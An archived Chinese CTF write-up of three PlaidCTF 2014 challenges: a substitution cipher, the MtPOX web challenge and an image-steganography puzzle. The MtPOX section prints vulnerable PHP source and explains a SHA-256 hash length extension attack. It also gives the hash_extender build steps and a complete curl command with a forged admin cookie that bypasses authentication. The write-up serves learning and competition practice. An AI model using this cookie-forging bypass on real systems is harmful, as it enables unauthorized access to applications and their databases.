---
title: '[CTF]PlaidCTF-2014-twenty/mtpox/doge_stege-Writeup'
author: le4f
blog_name: Sword Soul
blog_url: https://le4f.net/
source_url: https://le4f.net/post/writeup/-ctf-plaidctf-2014-twenty_mtpox_doge_stege-writeup
published_at: '2026-12-29'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- 安全攻防
summary: 关注安全攻防与文字工作者
license: 版权归原作者所有
content_hash: sha256:8997a19872e3cb3b11d487f424ab13bfb6f6c6212adc774682b01b5aff0f0c98
---

> **原文标题**：[CTF]PlaidCTF-2014-twenty/mtpox/doge_stege-Writeup
> **作者 / 博客**：le4f（[Sword Soul](https://le4f.net/)）
> **原文链接**：<https://le4f.net/post/writeup/-ctf-plaidctf-2014-twenty_mtpox_doge_stege-writeup>
> **发布日期**：2026-12-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## [CTF]PlaidCTF-2014-twenty/mtpox/doge_stege-Writeup

By

[Le4F](/) - 2014-04-15

---

### Twenty[MISC20]

说明：

> It's so far in the past, computers haven't even been imagined, let
> alone used. But somehow The Plague has already been here, building an
> evil army of hackers. Can you find his secret message.

Message:

```
fvoxoxfvwdepagxmwxfpukleofxhwevefuygzepfvexwfvufgeyfryedojhwffoyhxcwgmlxeylawfxfurwfvoxecfezfvwbecpfpeejuygoyfefvwxfpwwfxojumwuxfuffvwawuxflecaazubwjwoyfvwyepfvwuxfhwfjlopwckaohvfjlzopwoaahevupgwpfvuywjoywjdwyfufjupouvbuaajwuaoupkecygjwoyfvwuxxdofvyeacmwbvuzoyhlecpwzcbroyhdofvfvwgcgwdveheffvwrwlxfelecpxuzwuygfvexwfvufbuyfgempoyhxcofxbplfelecpcybawxujfexwffawgoxkcfwxfvechvflecgfubrawfvoxdofvuaoffawjepwfubfmcffvwyuhuoyzcghwkubrwpxogeyfryediubroxvwgufwupwswplfojwofvoyrezaorxuyhmcfxvofjuyfvwlpwubepkepufoeyuygojukwpxeyozobufoeyezzpwwgejzepuaaleczoaagebrwfxaorwfvufxubeybwkfzepwohyfeluaadvoawaudlwpxjcggldufwpuygfpexxfuaaecfezmcxoywxxoxiuoazepjwuyglecpwxcoyhjwbosoaalwnvomoffvoxoyfvwbecpfpeejheeygeofogupwlecbeyhpufcaufoeyxfvwzauhoxxoybwywdbplkfejohvfvuswyxumubrgeepxocxweagbplkfe
```

通过词频统计可得到结果，可通过在线网站：

进行解密。

![PCTF](https://le4f.net/img/pctf20141.png)

Flag机智的藏在最后:

> the flag is sincenewcryptomighthavensabackdoorsiuseoldcrypto

---

### 下面是神一样的MTPOX[WEB150]

首先是理想思路：

> The Plague has traveled back in time to create a cryptocurrency before
> Satoshi does in an attempt to quickly gain the resources required for
> his empire. As you step out of your time machine, you learn his
> exchange has stopped trades, due to some sort of bug. However, if you
> could break into the database and show a different story of where the
> coins went, we might be able to stop The Plague.

目标链接：

打开后很容易发现文件读取漏洞：

```
<?
  if (isset($_GET['page'])) {
    if (strstr($_GET['page'], "secrets")) { echo "ERROR!\n"; }
    else { readfile(basename($_GET['page'])); }
  }
  else {
    readfile("index");
  }
?>
```

过滤了secrets，导致无法读取*secrets*文件内容
继续翻看：

```
<?php
  require_once("secrets.php");
  $auth = false;
  if (isset($_COOKIE["auth"])) {
     $auth = unserialize($_COOKIE["auth"]);
     $hsh = $_COOKIE["hsh"];
     if ($hsh !== hash("sha256", $SECRET . strrev($_COOKIE["auth"]))) {
       $auth = false;
     }
  }
  else {
    $auth = false;
    $s = serialize($auth);
    setcookie("auth", $s);
    setcookie("hsh", hash("sha256", $SECRET . strrev($s)));
  }
  if ($auth) {
    if (isset($_GET['query'])) {
      $link = mysql_connect('localhost', $SQL_USER, $SQL_PASSWORD) or die('Could not connect: ' . mysql_error());
      mysql_select_db($SQL_DATABASE) or die('Could not select database');
      $qstr = mysql_real_escape_string($_GET['query']);
      $query = "SELECT amount FROM plaidcoin_wallets WHERE id=$qstr";
      $result = mysql_query($query) or die('Query failed: ' . mysql_error());
      $line = mysql_fetch_array($result, MYSQL_ASSOC);
      foreach ($line as $col_value) {
        echo "Wallet " . $_GET['query'] . " contains " . $col_value . " coins.";
      }
    } else {
       echo "<html><head><title>MtPOX Admin Page</title></head><body>Welcome to the admin panel!<br /><br /><form name='input' action='admin.php' method='get'>Wallet ID: <input type='text' name='query'><input type='submit' value='Submit Query'></form></body></html>";
    }
  }
  else echo "Sorry, not authorized.";
?>
```

可以看到只要绕过第一个判断，即通过

```
if ($auth)
```

后面就是分分钟注入的事情
在客户端无Cookie时，访问此页面可返回一Cookie:

> auth:b:0;
> hsh:ef16c2bffbcf0b7567217f292f9c2a9a50885e01e002fa34db34c0bb916ed5c3

其中b:0;是false序列化后的结果。
而在About页面，PPP描述：

> we make sure to authenticate admin cookies using an 8-byte salt. We
> figure that's too many bits to brute-force.

确定是8字节的secretkey，起初尝试用oclhashcat破解一天未果。
后来知道有这样的存在**哈希长度扩展攻击**

简单的说：
我们只需要知道一个明文对应的哈希，且知道Key长度，尽管不知道key的值，也能在message后面添加信息并计算出相应哈希。
这样就很明了了，我们已知

> SHA256(SECRET.";0:b")＝ef16c2bffbcf0b7567217f292f9c2a9a50885e01e002fa34db34c0bb916ed5c3

如果我们利用哈希长度扩展攻击，填充末尾为true的序列化(b:1;)后倒序，则经过unserialize("b:1;"+padding+"b:0;") 后得到的结果是"b:1;"即True，可通过此处验证。

```
git clone https://github.com/iagox86/hash_extender
cd hash_extender
make
```

完成tool编译后可生成我们需要的哈希与padding:

![PCTF](https://le4f.net/img/pctf20143.png)

倒序后得到Cookie

```
curl -b "auth=b%3a1%3b%60%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%80b%3a0%3b;hsh=967ca6fa9eacfe716cd74db1b1db85800e451ca85d29bd27782832b9faa16ae1" http://54.211.6.40/admin.php
<html><head><title>MtPOX Admin Page</title></head><body>Welcome to the admin panel!<br /><br /><form name='input' action='admin.php' method='get'>Wallet ID: <input type='text' name='query'><input type='submit' value='Submit Query'></form></body></html>
```

绕过后就简单了：

![PCTF](./images/01.webp)

拿到Flag
然后是我的解法：
由于没有被哈希扩展攻击的知识科普到，煎熬了一天的时间，终于通过搜索此题目的IP地址在pastbin得到了HINT~~;-(

---

### 最愉快的doge_stege

一个图片隐写，题目说明：

> You were startled to learn the The Plague has been behind many of the
> most popular internet memes. We believe he hides information in these
> funny pictures with steganography in order to broadcast his messages
> through time without detection. Find the hidden message, stop the
> signal.

图片下载后，没什么思路，一番搜索发现有神奇的工具

![PCTF](https://le4f.net/img/pctf20144.jpg)

本来工具玩来玩去也没发现什么特别之处，@Nobody一眼戳中要害，在随机图层中发现端倪并神奇的猜出了若隐若现的Flag：pctf{keep_doge_alive_2014}

@[Le4F](/) ::TEAM L::

From [Le4F'Blog](/)
